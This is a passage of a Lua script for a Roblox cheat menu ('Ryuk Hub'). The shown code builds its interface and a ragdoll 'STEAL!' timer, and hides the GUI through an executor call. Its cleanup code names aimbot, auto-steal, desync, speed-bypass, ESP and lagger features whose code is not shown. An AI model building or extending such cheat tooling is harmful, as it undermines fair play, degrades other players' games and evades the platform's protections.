        local t = _rtTimerDuration
        local lbl = getRagTimerLbl()
        if lbl then
            lbl.Visible = true
        end
        
        while t >= 0.0 do
            local char = LP.Character
            local hum = char and char:FindFirstChildOfClass("Humanoid")
            if not State.ragdollCountdownEnabled or not isConfirmedRagdoll(char, hum) then break end
            local currentLbl = getRagTimerLbl()
            if currentLbl then
                currentLbl.Text = string.format("%.1f", t)
                currentLbl.TextColor3 = getRagTimerColor(t)
            end
            task.wait(0.1)
            t = math.round((t - 0.1) * 10) / 10
        end
        
        local char = LP.Character
        local hum = char and char:FindFirstChildOfClass("Humanoid")
        local isStillRagdolled = State.ragdollCountdownEnabled and isConfirmedRagdoll(char, hum)
        local finalLbl = getRagTimerLbl()
        if isStillRagdolled and finalLbl then
            finalLbl.Text = "STEAL!"
            finalLbl.TextColor3 = Color3.fromRGB(80, 255, 120)
        end
        
        repeat 
            task.wait(0.1) 
        until (function()
            local c = LP.Character
            local currentHum = c and c:FindFirstChildOfClass("Humanoid")
            return not State.ragdollCountdownEnabled or not isConfirmedRagdoll(c, currentHum)
        end)()
        
        local endLbl = getRagTimerLbl()
        if endLbl then 
            endLbl.Text = "" 
            endLbl.Visible = false
        end
        _rtTimerActive = false
    end)
end

local function startRagTimerDetection(char)
    if not State.ragdollCountdownEnabled then return end
    setupRagTimerGui(char)
    
    local hum = char and char:FindFirstChildOfClass("Humanoid")
    if not hum then return end
    
    if isConfirmedRagdoll(char, hum) then startRagTimerGui() end

    if Conns.ragdollTimerState then Conns.ragdollTimerState:Disconnect() end
    Conns.ragdollTimerState = hum.StateChanged:Connect(function()
        if not State.ragdollCountdownEnabled then return end
        task.delay(0.15, function()
            if State.ragdollCountdownEnabled and isConfirmedRagdoll(char, hum) then startRagTimerGui() end
        end)
    end)
end

local function toggleRagdollCountdown(on)
    State.ragdollCountdownEnabled = on and true or false
    if State.ragdollCountdownEnabled then
        _rtTimerActive = false
        startRagTimerDetection(LP.Character)
    else
        _rtTimerActive = false
		if Conns.ragdollTimerState then Conns.ragdollTimerState:Disconnect(); Conns.ragdollTimerState = nil end
        local char = LP.Character
        if char then
            local head = char:FindFirstChild("Head")
            if head then
                local bb = head:FindFirstChild("RyukRagdollTimer")
                if bb then bb:Destroy() end
            end
        end
    end
end

State.trackConnection(LP.CharacterAdded:Connect(function(char)
    task.wait(0.5)
    if not State.instanceToken.alive then return end
    if State.ragdollCountdownEnabled then
        _rtTimerActive = false
        startRagTimerDetection(char)
    end
end))

-- ============================================================
-- CLEANUP (removed insta reset and fly related)
-- ============================================================
local originalCleanup = State.instanceToken.cleanup
State.instanceToken.cleanup = function()
    destroyLaggerUI()
    destroySpeedBypassUI()
    destroySkinChangerUI()  -- added for skin changer
    State.musicUI.destroy()
	if disableAdvancedFpsOptimizer then pcall(disableAdvancedFpsOptimizer) end

    _rtTimerActive = false
	if Conns.ragdollTimerState then Conns.ragdollTimerState:Disconnect(); Conns.ragdollTimerState = nil end
    local char = LP.Character
    if char then
        local head = char:FindFirstChild("Head")
        if head then
            local bb = head:FindFirstChild("RyukRagdollTimer")
            if bb then bb:Destroy() end
        end
    end
    destroySpeedBoost()
    if boostConn then
        pcall(function() boostConn:Disconnect() end)
        boostConn = nil
    end
    if originalCleanup then originalCleanup() end
end

for _,n in pairs({"RyukHub","RYUK HUB","RyukMobileButtons","RyukStealBar","SpeedBillboard","RyukSpeedFixed","MommyHub","KawaiiHub"}) do
	local coreObject=game:GetService("CoreGui"):FindFirstChild(n,true); if coreObject then coreObject:Destroy() end
	local playerGui=LP:FindFirstChildOfClass("PlayerGui")
	local playerObject=playerGui and playerGui:FindFirstChild(n,true); if playerObject then playerObject:Destroy() end
end

local C = {
	void   = Color3.fromRGB(5,5,7),
	ink    = Color3.fromRGB(9,9,12),
	card   = Color3.fromRGB(12,12,16),
	row    = Color3.fromRGB(16,16,21),
	pink   = Color3.fromRGB(92,92,102),
	purple = Color3.fromRGB(32,32,38),
	rose   = Color3.fromRGB(22,22,27),
	lpink  = Color3.fromRGB(150,150,160),
	white  = Color3.fromRGB(255,255,255),
	dim    = Color3.fromRGB(142,142,152),
	gold   = Color3.fromRGB(225,225,230),
	border = Color3.fromRGB(42,42,50),
	on     = Color3.fromRGB(238,238,242),
	off    = Color3.fromRGB(27,27,33),
}

local function tw(o,t,p,s,d)
	TweenService:Create(o,TweenInfo.new(t,s or Enum.EasingStyle.Quad,d or Enum.EasingDirection.Out),p):Play()
end

if not State.instanceToken.alive then return end
local gui=Instance.new("ScreenGui")
gui.Name="RyukHub"; gui.ResetOnSpawn=false; gui.DisplayOrder=1000; gui.IgnoreGuiInset=true
gui.ZIndexBehavior=Enum.ZIndexBehavior.Sibling
-- Keep every menu button enabled for a single mouse, touch, or pad activation.
State.prepareMenuButton=function(object)
	if object:IsA("GuiButton") then
		object.Active=true
		pcall(function() object.Interactable=true end)
	end
end
for _,object in ipairs(gui:GetDescendants()) do State.prepareMenuButton(object) end
State.trackConnection(gui.DescendantAdded:Connect(State.prepareMenuButton))
pcall(function() if syn and syn.protect_gui then syn.protect_gui(gui) end end)
if not pcall(function() gui.Parent=game:GetService("CoreGui") end) then
	gui.Parent=LP:WaitForChild("PlayerGui")
end

State.instanceToken.cleanup=function()
	State.instanceToken.alive=false
	local function runStop(callback)
		if type(callback)=="function" then pcall(callback) end
	end
	runStop(State.AutoPlay and State.AutoPlay.stop)
	runStop(State.AutoPlay and State.AutoPlay.clearWaypointESP)
	runStop(stopAutoSteal)
	runStop(stopBatAimbot)
	runStop(stopDesyncBat)
	runStop(stopAntiDesync)
	runStop(stopDropBrainrot)
	runStop(stopAnimToggle)
	runStop(stopRembembiAnim)
	runStop(stopZombieMode)
	runStop(stopBatCounter)
	runStop(stopEsp)
	runStop(stopTracer)
	runStop(stopAutoTP)
	runStop(destroyMobileButtons)
	destroySpeedBypassUI()
	destroySkinChangerUI()
	State.musicUI.destroy()
	local function disconnectAll(value,seen)
		if seen[value] then return end; seen[value]=true
		if typeof(value)=="RBXScriptConnection" then pcall(function() value:Disconnect() end); return end
		if type(value)=="table" then for _,item in pairs(value) do disconnectAll(item,seen) end end
	end
	disconnectAll(Conns,{})
	disconnectAll(State.stealBarDragConns or {},{})
	disconnectAll(State.CustomFont or {},{})
	destroySpeedBoost()
	if boostConn then
		pcall(function() boostConn:Disconnect() end)
		boostConn = nil
	end
	destroyLaggerUI()
	pcall(function() gui:Destroy() end)
	for _,name in ipairs({"RyukHub","RyukMobileButtons","SpeedBillboard","RyukSpeedFixed","RyukStealBar","RyukAutoPlayPanel","RyukKawatanAutoPlay"}) do
		local core=game:GetService("CoreGui"):FindFirstChild(name,true); if core then core:Destroy() end
		local playerGui=LP:FindFirstChildOfClass("PlayerGui"); local object=playerGui and playerGui:FindFirstChild(name,true); if object then object:Destroy() end
	end
end

shadow=Instance.new("Frame",gui)
shadow.Size=UDim2.new(0,360,0,380); shadow.Position=UDim2.new(0,26,0,26)
shadow.BackgroundColor3=C.ink; shadow.BackgroundTransparency=1; shadow.BorderSizePixel=0
Instance.new("UICorner",shadow).CornerRadius=UDim.new(0,22)

root=Instance.new("Frame",gui)
root.Name="RyukHub_Root"
root.Size=UDim2.new(0,360,0,380)
root.Position=UDim2.new(0,26,0,26)
root.BackgroundColor3=C.void
root.BackgroundTransparency=0.02
root.BorderSizePixel=0
root.Active=true
root.ClipsDescendants=true
Instance.new("UICorner",root).CornerRadius=UDim.new(0,18)
rootStroke=Instance.new("UIStroke",root); rootStroke.Color=C.border; rootStroke.Thickness=1
rootStroke.ApplyStrokeMode=Enum.ApplyStrokeMode.Border; rootStroke.Transparency=1
outlineFrame=Instance.new("Frame",root)
outlineFrame.Name="FullBlackOutline"; outlineFrame.Size=UDim2.new(1,-4,1,-4); outlineFrame.Position=UDim2.fromOffset(2,2)
outlineFrame.BackgroundTransparency=1; outlineFrame.BorderSizePixel=0; outlineFrame.ZIndex=0; outlineFrame.Active=false
Instance.new("UICorner",outlineFrame).CornerRadius=UDim.new(0,15)
outlineStroke=Instance.new("UIStroke",outlineFrame)
outlineStroke.Color=Color3.fromRGB(0,0,0); outlineStroke.Thickness=1.5; outlineStroke.Transparency=0
outlineStroke.ApplyStrokeMode=Enum.ApplyStrokeMode.Border

closeBtnRef=nil
function makeDraggable(frame,sh,isMain,handle)
	local activeInput,ds,sp; local ss,sc
	local dragHandle=handle or frame
	dragHandle.Active=true
	State.trackConnection(dragHandle.InputBegan:Connect(function(i)
		if activeInput then return end
		if i.UserInputType==Enum.UserInputType.MouseButton1 or i.UserInputType==Enum.UserInputType.Touch then
			activeInput=i; ds=i.Position; sp=frame.Position
			ss=sh and sh.Position or nil
			sc=(isMain and closeBtnRef and closeBtnRef.Parent==gui) and closeBtnRef.Position or nil
		end
	end))
	State.trackConnection(UIS.InputChanged:Connect(function(i)
		if not activeInput or not frame.Visible then return end
		local mouseDrag=activeInput.UserInputType==Enum.UserInputType.MouseButton1 and i.UserInputType==Enum.UserInputType.MouseMovement
		local touchDrag=activeInput.UserInputType==Enum.UserInputType.Touch and i==activeInput
		if mouseDrag or touchDrag then
			local dx=i.Position.X-ds.X; local dy=i.Position.Y-ds.Y
			frame.Position=UDim2.new(sp.X.Scale,sp.X.Offset+dx,sp.Y.Scale,sp.Y.Offset+dy)
			if sh and ss then sh.Position=UDim2.new(ss.X.Scale,ss.X.Offset+dx,ss.Y.Scale,ss.Y.Offset+dy) end
			if isMain and closeBtnRef and closeBtnRef.Parent==gui and sc then closeBtnRef.Position=UDim2.new(sc.X.Scale,sc.X.Offset+dx,sc.Y.Scale,sc.Y.Offset+dy) end
		end
	end))
	State.trackConnection(UIS.InputEnded:Connect(function(i)
		if i==activeInput then activeInput=nil end
	end))
end

portrait=Instance.new("Frame",root)
portrait.Size=UDim2.new(0,102,1,0); portrait.Position=UDim2.new(0,0,0,0)
portrait.BackgroundColor3=C.ink; portrait.BackgroundTransparency=0; portrait.BorderSizePixel=0; portrait.ClipsDescendants=true
Instance.new("UICorner",portrait).CornerRadius=UDim.new(0,18)

girlImg=Instance.new("ImageLabel",portrait)
girlImg.Size=UDim2.fromScale(1,1); girlImg.Position=UDim2.fromOffset(0,0); girlImg.BackgroundTransparency=1
girlImg.Image=IMG_BG; girlImg.ScaleType=Enum.ScaleType.Stretch; girlImg.ImageTransparency=0.88; girlImg.ZIndex=1
Instance.new("UICorner",girlImg).CornerRadius=UDim.new(0,18)

vignette=Instance.new("Frame",portrait)
vignette.Size=UDim2.new(0.55,0,1,0); vignette.Position=UDim2.new(0.45,0,0,0)
vignette.BackgroundColor3=C.void; vignette.BorderSizePixel=0; vignette.ZIndex=2
vigGrad=Instance.new("UIGradient",vignette)
vigGrad.Color=ColorSequence.new({ColorSequenceKeypoint.new(0,Color3.new(0,0,0)),ColorSequenceKeypoint.new(1,Color3.new(0,0,0))})
vigGrad.Transparency=NumberSequence.new({NumberSequenceKeypoint.new(0,1),NumberSequenceKeypoint.new(1,0)})

portBottom=Instance.new("Frame",portrait)
portBottom.Size=UDim2.new(1,0,0.35,0); portBottom.Position=UDim2.new(0,0,0.65,0)
portBottom.BackgroundColor3=C.void; portBottom.BorderSizePixel=0; portBottom.ZIndex=2
Instance.new("UICorner",portBottom).CornerRadius=UDim.new(0,18)
pbGrad=Instance.new("UIGradient",portBottom)
pbGrad.Transparency=NumberSequence.new({NumberSequenceKeypoint.new(0,1),NumberSequenceKeypoint.new(1,0)})
pbGrad.Rotation=90

nameTag=Instance.new("TextLabel",portrait)
nameTag.Size=UDim2.new(1,-16,0,26); nameTag.Position=UDim2.new(0,12,0,14)
nameTag.BackgroundTransparency=1; nameTag.Text="RYUK HUB"
nameTag.TextColor3=C.white; nameTag.Font=Enum.Font.GothamBlack; nameTag.TextSize=15
nameTag.TextXAlignment=Enum.TextXAlignment.Left; nameTag.ZIndex=3

nameLine=Instance.new("Frame",portrait)
nameLine.Size=UDim2.new(0,44,0,2); nameLine.Position=UDim2.new(0,12,0,42)
nameLine.BackgroundColor3=C.pink; nameLine.BorderSizePixel=0; nameLine.ZIndex=3
nlGrad=Instance.new("UIGradient",nameLine)
nlGrad.Color=ColorSequence.new({ColorSequenceKeypoint.new(0,C.pink),ColorSequenceKeypoint.new(0.55,C.lpink),ColorSequenceKeypoint.new(1,C.purple)})

byTag=Instance.new("TextLabel",portrait)
byTag.Size=UDim2.new(1,-16,0,14); byTag.Position=UDim2.new(0,8,1,-18)
byTag.BackgroundTransparency=1; byTag.Text="@ryukhub"
byTag.TextColor3=C.dim; byTag.Font=Enum.Font.Gotham; byTag.TextSize=9
byTag.TextXAlignment=Enum.TextXAlignment.Left; byTag.ZIndex=3

profileHello=Instance.new("TextLabel",portrait)
profileHello.Size=UDim2.new(1,0,0,18); profileHello.Position=UDim2.new(0,0,1,-128)
profileHello.BackgroundTransparency=1; profileHello.Text="DEATH NOTE"
profileHello.TextColor3=C.white; profileHello.Font=Enum.Font.GothamBlack; profileHello.TextSize=11; profileHello.ZIndex=4
profileAvatar=Instance.new("ImageLabel",portrait)
profileAvatar.Size=UDim2.new(0,48,0,48); profileAvatar.Position=UDim2.new(0.5,-24,1,-106)
profileAvatar.BackgroundColor3=C.row; profileAvatar.Image=IMG_BG; profileAvatar.ScaleType=Enum.ScaleType.Crop; profileAvatar.ZIndex=4
Instance.new("UICorner",profileAvatar).CornerRadius=UDim.new(1,0)
profileStroke=Instance.new("UIStroke",profileAvatar); profileStroke.Color=C.white; profileStroke.Thickness=2
profileName=Instance.new("TextLabel",portrait)
profileName.Size=UDim2.new(1,-8,0,16); profileName.Position=UDim2.new(0,4,1,-54)
profileName.BackgroundTransparency=1; profileName.Text="Ryuk"
profileName.TextColor3=C.white; profileName.Font=Enum.Font.GothamBold; profileName.TextSize=9; profileName.ZIndex=4

divLine=Instance.new("Frame",root)
divLine.Size=UDim2.new(0,1,1,0); divLine.Position=UDim2.new(0,102,0,0)
divLine.BackgroundColor3=C.border; divLine.BorderSizePixel=0; divLine.ZIndex=5

ctrl=Instance.new("Frame",root)
ctrl.Size=UDim2.new(0,257,1,0); ctrl.Position=UDim2.new(0,103,0,0)
ctrl.BackgroundColor3=C.card; ctrl.BackgroundTransparency=0.05; ctrl.BorderSizePixel=0
ctrl.ClipsDescendants=true
Instance.new("UICorner",ctrl).CornerRadius=UDim.new(0,18)

ctrlBgImg=Instance.new("ImageLabel",ctrl)
ctrlBgImg.Size=UDim2.fromScale(1,1); ctrlBgImg.Position=UDim2.fromOffset(0,0)
ctrlBgImg.BackgroundTransparency=1
ctrlBgImg.Image=IMG_RIGHT_PANEL
ctrlBgImg.ScaleType=Enum.ScaleType.Stretch
ctrlBgImg.ImageTransparency=0.15
ctrlBgImg.ZIndex=0
Instance.new("UICorner",ctrlBgImg).CornerRadius=UDim.new(0,18)

ctrlOverlay=Instance.new("Frame",ctrl)
ctrlOverlay.Size=UDim2.new(1,0,1,0); ctrlOverlay.Position=UDim2.new(0,0,0,0)
ctrlOverlay.BackgroundColor3=Color3.fromRGB(0,0,0)
ctrlOverlay.BackgroundTransparency=0.4
ctrlOverlay.BorderSizePixel=0
ctrlOverlay.ZIndex=1
Instance.new("UICorner",ctrlOverlay).CornerRadius=UDim.new(0,18)

topAccent=Instance.new("Frame",root)
topAccent.Size=UDim2.new(1,-36,0,2); topAccent.Position=UDim2.new(0,18,0,1); topAccent.BackgroundColor3=C.pink; topAccent.BorderSizePixel=0; topAccent.ZIndex=6
topAccent.Visible=false
taGrad=Instance.new("UIGradient",topAccent)
taGrad.Color=ColorSequence.new({ColorSequenceKeypoint.new(0,C.pink),ColorSequenceKeypoint.new(0.5,C.lpink),ColorSequenceKeypoint.new(1,C.purple)})

headerTitle=Instance.new("TextLabel",ctrl)
headerTitle.Size=UDim2.new(1,-48,0,38); headerTitle.Position=UDim2.new(0,14,0,4)
headerTitle.BackgroundTransparency=1; headerTitle.Text="RYUK CONTROL"
headerTitle.TextColor3=C.white; headerTitle.Font=Enum.Font.GothamBlack; headerTitle.TextSize=13
headerTitle.TextXAlignment=Enum.TextXAlignment.Left; headerTitle.ZIndex=7
headerSub=Instance.new("TextLabel",ctrl)
headerSub.Size=UDim2.new(0.45,-34,0,24); headerSub.Position=UDim2.new(0.55,0,0,11)
headerSub.BackgroundTransparency=1; headerSub.Text="death is watching"
headerSub.TextColor3=C.dim; headerSub.Font=Enum.Font.Gotham; headerSub.TextSize=8
headerSub.TextXAlignment=Enum.TextXAlignment.Right; headerSub.ZIndex=7; headerSub.Visible=false
makeDraggable(root,shadow,true,headerTitle)
makeDraggable(root,shadow,true,nameTag)

closeBtn=Instance.new("TextButton",root)
closeBtn.Size=UDim2.new(0,20,0,20); closeBtn.Position=UDim2.new(1,-26,0,8)
closeBtn.BackgroundColor3=C.rose; closeBtn.BorderSizePixel=0
closeBtn.Text="X"; closeBtn.TextColor3=C.white; closeBtn.Font=Enum.Font.GothamBlack; closeBtn.TextSize=10; closeBtn.ZIndex=50
Instance.new("UICorner",closeBtn).CornerRadius=UDim.new(1,0)
Instance.new("UIStroke",closeBtn).Color=C.pink
closeBtnRef=closeBtn
closeBtn.MouseEnter:Connect(function() tw(closeBtn,0.1,{BackgroundColor3=C.pink}) end)
closeBtn.MouseLeave:Connect(function() tw(closeBtn,0.1,{BackgroundColor3=C.rose}) end)

mini=Instance.new("TextButton",gui)
mini.Name="RyukMini"; mini.Size=UDim2.new(0,46,0,34); mini.Position=UDim2.new(0,26,0,26)
mini.BackgroundColor3=Color3.fromRGB(0,0,0); mini.BorderSizePixel=1; mini.BorderColor3=Color3.fromRGB(30,30,30)
mini.Text="R"; mini.TextColor3=Color3.fromRGB(255,255,255)
mini.Font=Enum.Font.GothamBlack; mini.TextSize=18; mini.ZIndex=20; mini.Visible=false
Instance.new("UICorner",mini).CornerRadius=UDim.new(0,10)
local miniStroke=Instance.new("UIStroke",mini); miniStroke.Color=Color3.fromRGB(40,40,40); miniStroke.Thickness=1
mini.Activated:Connect(function()
	State.guiVisible=true; root.Visible=true; shadow.Visible=true; mini.Visible=false; closeBtn.Visible=true
	pbFrame.Visible=true
end)
makeDraggable(mini)

closeBtn.Activated:Connect(function()
	State.guiVisible=false
	root.Visible=false
	shadow.Visible=false
	closeBtn.Visible=false
	mini.Visible=true
	pbFrame.Visible=true
end)

local function toggleGuiVis()
	State.guiVisible=not State.guiVisible
	root.Visible=State.guiVisible
	shadow.Visible=State.guiVisible
	if closeBtn then closeBtn.Visible=State.guiVisible end
	mini.Visible=not State.guiVisible
	pbFrame.Visible=true
end

TAB_NAMES = {"Speed","Bat Aimbot","Mechanics","Movement","Performance","Settings"}
tabBtns   = {}
tabPages  = {}
activePage = nil

tabBar=Instance.new("Frame",portrait)
tabBar.Size=UDim2.new(1,-16,0,178); tabBar.Position=UDim2.new(0,8,0,64)
tabBar.BackgroundColor3=C.ink; tabBar.BackgroundTransparency=0.3; tabBar.BorderSizePixel=0; tabBar.ZIndex=5
tabLL=Instance.new("UIListLayout",tabBar)
tabLL.FillDirection=Enum.FillDirection.Vertical
tabLL.SortOrder=Enum.SortOrder.LayoutOrder
tabLL.HorizontalAlignment=Enum.HorizontalAlignment.Left
tabLL.Padding=UDim.new(0,6)
tabPad=Instance.new("UIPadding",tabBar)
tabPad.PaddingLeft=UDim.new(0,4); tabPad.PaddingRight=UDim.new(0,4); tabPad.PaddingTop=UDim.new(0,4); tabPad.PaddingBottom=UDim.new(0,4)

tabBottomLine=Instance.new("Frame",ctrl)
tabBottomLine.Size=UDim2.new(1,-20,0,1); tabBottomLine.Position=UDim2.new(0,10,0,48)
tabBottomLine.BackgroundColor3=C.border; tabBottomLine.BorderSizePixel=0; tabBottomLine.ZIndex=6

tabSlider=Instance.new("Frame",portrait)
tabSlider.Size=UDim2.new(0,3,0,21); tabSlider.Position=UDim2.new(0,0,0,68)
tabSlider.BackgroundColor3=C.pink; tabSlider.BorderSizePixel=0; tabSlider.ZIndex=7
Instance.new("UICorner",tabSlider).CornerRadius=UDim.new(1,0)

pageHost=Instance.new("Frame",ctrl)
pageHost.Size=UDim2.new(1,0,1,-52); pageHost.Position=UDim2.new(0,0,0,52)
pageHost.BackgroundTransparency=1; pageHost.BorderSizePixel=0; pageHost.ClipsDescendants=true; pageHost.ZIndex=4

function makePage()
	local sf=Instance.new("ScrollingFrame",pageHost)
	sf.Size=UDim2.new(1,0,1,0); sf.BackgroundTransparency=1; sf.BorderSizePixel=0
	sf.ScrollBarThickness=2; sf.ScrollBarImageColor3=C.pink
	sf.AutomaticCanvasSize=Enum.AutomaticSize.Y; sf.CanvasSize=UDim2.new(0,0,0,0)
	sf.Visible=false; sf.ZIndex=4
	local ll=Instance.new("UIListLayout",sf); ll.SortOrder=Enum.SortOrder.LayoutOrder; ll.Padding=UDim.new(0,2)
	local pp=Instance.new("UIPadding",sf)
	pp.PaddingLeft=UDim.new(0,6); pp.PaddingRight=UDim.new(0,6)
	pp.PaddingTop=UDim.new(0,6); pp.PaddingBottom=UDim.new(0,8)
	return sf
end

pages={}; for _,n in ipairs(TAB_NAMES) do pages[n]=makePage() end
pages["_Hidden"]=makePage(); pages["Skin Changer"]=makePage()
pageOrder={Speed=1,["Bat Aimbot"]=2,Mechanics=3,Movement=4,Performance=5,Settings=6,["Skin Changer"]=7}
sliderOffsets={68,97,126,155,184,213,242}

function switchTab(name)
	if activePage then activePage.Visible=false end
	activePage=pages[name]; activePage.Visible=true
	local idx=pageOrder[name]
	tw(tabSlider,0.2,{Position=UDim2.new(0,0,0,sliderOffsets[idx])})
	headerTitle.Text=name:upper()
	for n,btn in pairs(tabBtns) do
		if n==name then
			tw(btn,0.15,{BackgroundColor3=C.pink,BackgroundTransparency=0}); btn.TextColor3=C.white
		else
			tw(btn,0.15,{BackgroundColor3=C.ink,BackgroundTransparency=0.5}); btn.TextColor3=C.dim
		end
	end
end

for i,name in ipairs(TAB_NAMES) do
	local btn=Instance.new("TextButton",tabBar)
	btn.Size=UDim2.new(1,0,0,23); btn.BackgroundColor3=name=="Speed" and C.rose or C.ink
	btn.BackgroundTransparency=name=="Speed" and 0 or 0.5; btn.BorderSizePixel=0
	btn.Text="  "..name; btn.TextColor3=name=="Speed" and C.white or C.dim
	btn.TextXAlignment=Enum.TextXAlignment.Left; btn.Font=Enum.Font.GothamBold; btn.TextSize=10; btn.LayoutOrder=i
	Instance.new("UICorner",btn).CornerRadius=UDim.new(0,5)
	tabBtns[name]=btn
	btn.Activated:Connect(function() switchTab(name) end)
end
activePage=pages["Speed"]; activePage.Visible=true

ROW_H = 30

rowCounts={Speed=0,["Bat Aimbot"]=0,Mechanics=0,Movement=0,Performance=0,Settings=0,["Skin Changer"]=0,_Hidden=0}
function nextLO(pg) rowCounts[pg]=rowCounts[pg]+1; return rowCounts[pg] end

function gap(pg,h2)
	local f=Instance.new("Frame",pages[pg]); f.Size=UDim2.new(1,0,0,h2 or 3)
	f.BackgroundTransparency=1; f.BorderSizePixel=0; f.LayoutOrder=nextLO(pg)
end
function sect(pg,label)
	local f=Instance.new("Frame",pages[pg]); f.Size=UDim2.new(1,0,0,18)
	f.BackgroundTransparency=1; f.BorderSizePixel=0; f.LayoutOrder=nextLO(pg)
	local bar=Instance.new("Frame",f); bar.Size=UDim2.new(0,2,1,0); bar.BackgroundColor3=C.pink; bar.BorderSizePixel=0
	Instance.new("UICorner",bar).CornerRadius=UDim.new(1,0)
	local lbl=Instance.new("TextLabel",f); lbl.Size=UDim2.new(1,-10,1,0); lbl.Position=UDim2.new(0,8,0,0)
	lbl.BackgroundTransparency=1; lbl.Text=label:upper()
	lbl.TextColor3=C.white; lbl.Font=Enum.Font.GothamBold; lbl.TextSize=9; lbl.TextXAlignment=Enum.TextXAlignment.Left
end
function div(pg)
	local f=Instance.new("Frame",pages[pg]); f.Size=UDim2.new(1,0,0,1)
	f.BackgroundColor3=C.border; f.BorderSizePixel=0; f.LayoutOrder=nextLO(pg)
	local g2=Instance.new("UIGradient",f)
	g2.Color=ColorSequence.new({ColorSequenceKeypoint.new(0,C.card),ColorSequenceKeypoint.new(0.3,C.border),ColorSequenceKeypoint.new(0.7,C.border),ColorSequenceKeypoint.new(1,C.card)})
end

function mkRow(pg,h2)
	local f=Instance.new("Frame",pages[pg]); f.Size=UDim2.new(1,0,0,h2 or ROW_H)
	f.BackgroundColor3=C.row; f.BackgroundTransparency=0.45; f.BorderSizePixel=0; f.LayoutOrder=nextLO(pg)
	Instance.new("UICorner",f).CornerRadius=UDim.new(0,7)
	local rs=Instance.new("UIStroke",f); rs.Color=C.border; rs.Thickness=1
	f.MouseEnter:Connect(function() tw(f,0.1,{BackgroundTransparency=0.2}); tw(rs,0.1,{Color=C.pink}) end)
	f.MouseLeave:Connect(function() tw(f,0.1,{BackgroundTransparency=0.45}); tw(rs,0.1,{Color=C.border}) end)
	return f,rs
end

function mkLbl(parent,txt,x,y,w,h2,size,color,font,align)
	local l=Instance.new("TextLabel",parent)
	l.Size=UDim2.new(w or 0.55,0,0,h2 or ROW_H); l.Position=UDim2.new(0,x or 8,0,y or 0)
	l.BackgroundTransparency=1; l.Text=txt; l.TextColor3=color or C.white
	l.Font=font or Enum.Font.GothamBold; l.TextSize=size or 10
	l.TextXAlignment=align or Enum.TextXAlignment.Left; return l
end

function mkToggle(pg,label,defKey,defOn,onToggle,onKeyChange)
	local row,rs=mkRow(pg,ROW_H)
	mkLbl(row,label,8,0,0,ROW_H,10,C.white,Enum.Font.GothamBold)

	local keyBtn=nil
	if defKey then
		keyBtn=Instance.new("TextButton",row); keyBtn.Size=UDim2.new(0,48,0,18); keyBtn.Position=UDim2.new(1,-100,0.5,-9)
		keyBtn.BackgroundColor3=C.ink; keyBtn.BorderSizePixel=0; keyBtn.Text=State.Controller.displayName(defKey)
		keyBtn.TextColor3=C.white; keyBtn.Font=Enum.Font.GothamBold; keyBtn.TextSize=8; keyBtn.ZIndex=5
		Instance.new("UICorner",keyBtn).CornerRadius=UDim.new(0,4)
		local ks=Instance.new("UIStroke",keyBtn); ks.Color=C.border; ks.Thickness=1
		local kl=false; local kconn
		local function kStop(k)
			kl=false; if kconn then kconn:Disconnect(); kconn=nil end
			tw(ks,0.1,{Color=C.border}); keyBtn.TextColor3=C.white
			if k then keyBtn.Text=State.Controller.displayName(k); if onKeyChange then onKeyChange(k) end end
		end
		keyBtn.Activated:Connect(function()
			if kl then kStop(Enum.KeyCode.Unknown); return end
			kl=true; keyBtn.Text="..."; keyBtn.TextColor3=C.white; tw(ks,0.1,{Color=C.pink})
			kconn=State.trackConnection(UIS.InputBegan:Connect(function(i)
				if not kl then return end
				if i.UserInputType~=Enum.UserInputType.Keyboard then return end
				if i.KeyCode==Enum.KeyCode.Escape then kStop(nil); return end
				if i.KeyCode==Enum.KeyCode.Backspace or i.KeyCode==Enum.KeyCode.Delete then kStop(Enum.KeyCode.Unknown); return end
				kStop(i.KeyCode)
			end))
		end)
	end

	local pill=Instance.new("Frame",row); pill.Size=UDim2.new(0,34,0,17); pill.Position=UDim2.new(1,-40,0.5,-8.5)
	pill.BackgroundColor3=defOn and C.on or C.off; pill.BorderSizePixel=0; pill.ZIndex=5
	Instance.new("UICorner",pill).CornerRadius=UDim.new(1,0)
	local ps=Instance.new("UIStroke",pill); ps.Color=defOn and C.white or C.border; ps.Thickness=1
	local knob=Instance.new("Frame",pill); knob.Size=UDim2.new(0,12,0,12)
	knob.Position=defOn and UDim2.new(1,-15,0.5,-6) or UDim2.new(0,3,0.5,-6)
	knob.BackgroundColor3=defOn and C.ink or C.dim; knob.BorderSizePixel=0; knob.ZIndex=6
	Instance.new("UICorner",knob).CornerRadius=UDim.new(1,0)

	local isOn=defOn or false
	local function setV(on)
		isOn=on
		tw(pill,0.16,{BackgroundColor3=on and C.on or C.off})
		tw(ps,0.16,{Color=on and C.white or C.border})
		tw(knob,0.18,{Position=on and UDim2.new(1,-15,0.5,-6) or UDim2.new(0,3,0.5,-6),BackgroundColor3=on and C.ink or C.dim},Enum.EasingStyle.Back)
	end
	local clk=Instance.new("TextButton",row); clk.Size=UDim2.new(1,0,1,0)
	clk.BackgroundTransparency=1; clk.Text=""; clk.ZIndex=7; clk.Active=true
	clk.Activated:Connect(function() isOn=not isOn; setV(isOn); if onToggle then pcall(onToggle,isOn) end end)
	if keyBtn then keyBtn.ZIndex=8 end; pill.ZIndex=5; knob.ZIndex=6
	return setV,keyBtn
end

function mkInput(pg,label,default,onChange)
	local row=mkRow(pg,ROW_H)
	mkLbl(row,label,8,0,0,ROW_H,10,C.white,Enum.Font.GothamBold)
	local box=Instance.new("TextBox",row); box.Size=UDim2.new(0,70,0,20); box.Position=UDim2.new(1,-74,0.5,-10)
	box.BackgroundColor3=C.ink; box.BackgroundTransparency=0.1; box.BorderSizePixel=0
	box.Text=tostring(default); box.TextColor3=C.white; box.Font=Enum.Font.GothamBold; box.TextSize=10; box.ClearTextOnFocus=false
	if UIS.TouchEnabled then
		box.InputBegan:Connect(function(input)
			if input.UserInputType==Enum.UserInputType.Touch then task.defer(function() if box.Parent then box:CaptureFocus() end end) end
		end)
	end
	Instance.new("UICorner",box).CornerRadius=UDim.new(0,5)
	local bs=Instance.new("UIStroke",box); bs.Color=C.border; bs.Thickness=1
	box.Focused:Connect(function() tw(bs,0.1,{Color=C.pink}) end)
	box.FocusLost:Connect(function()
		tw(bs,0.1,{Color=C.border})
		if onChange then local n=tonumber(box.Text); if n then onChange(box.Text) else box.Text=tostring(default) end end
	end)
	return box
end

function mkStatus(pg,label,val)
	local row=mkRow(pg,ROW_H)
	mkLbl(row,label,8,0,0.5,ROW_H,10,C.white,Enum.Font.GothamBold)
	local v=Instance.new("TextLabel",row); v.Size=UDim2.new(0.45,-6,1,0); v.Position=UDim2.new(0.52,0,0,0)
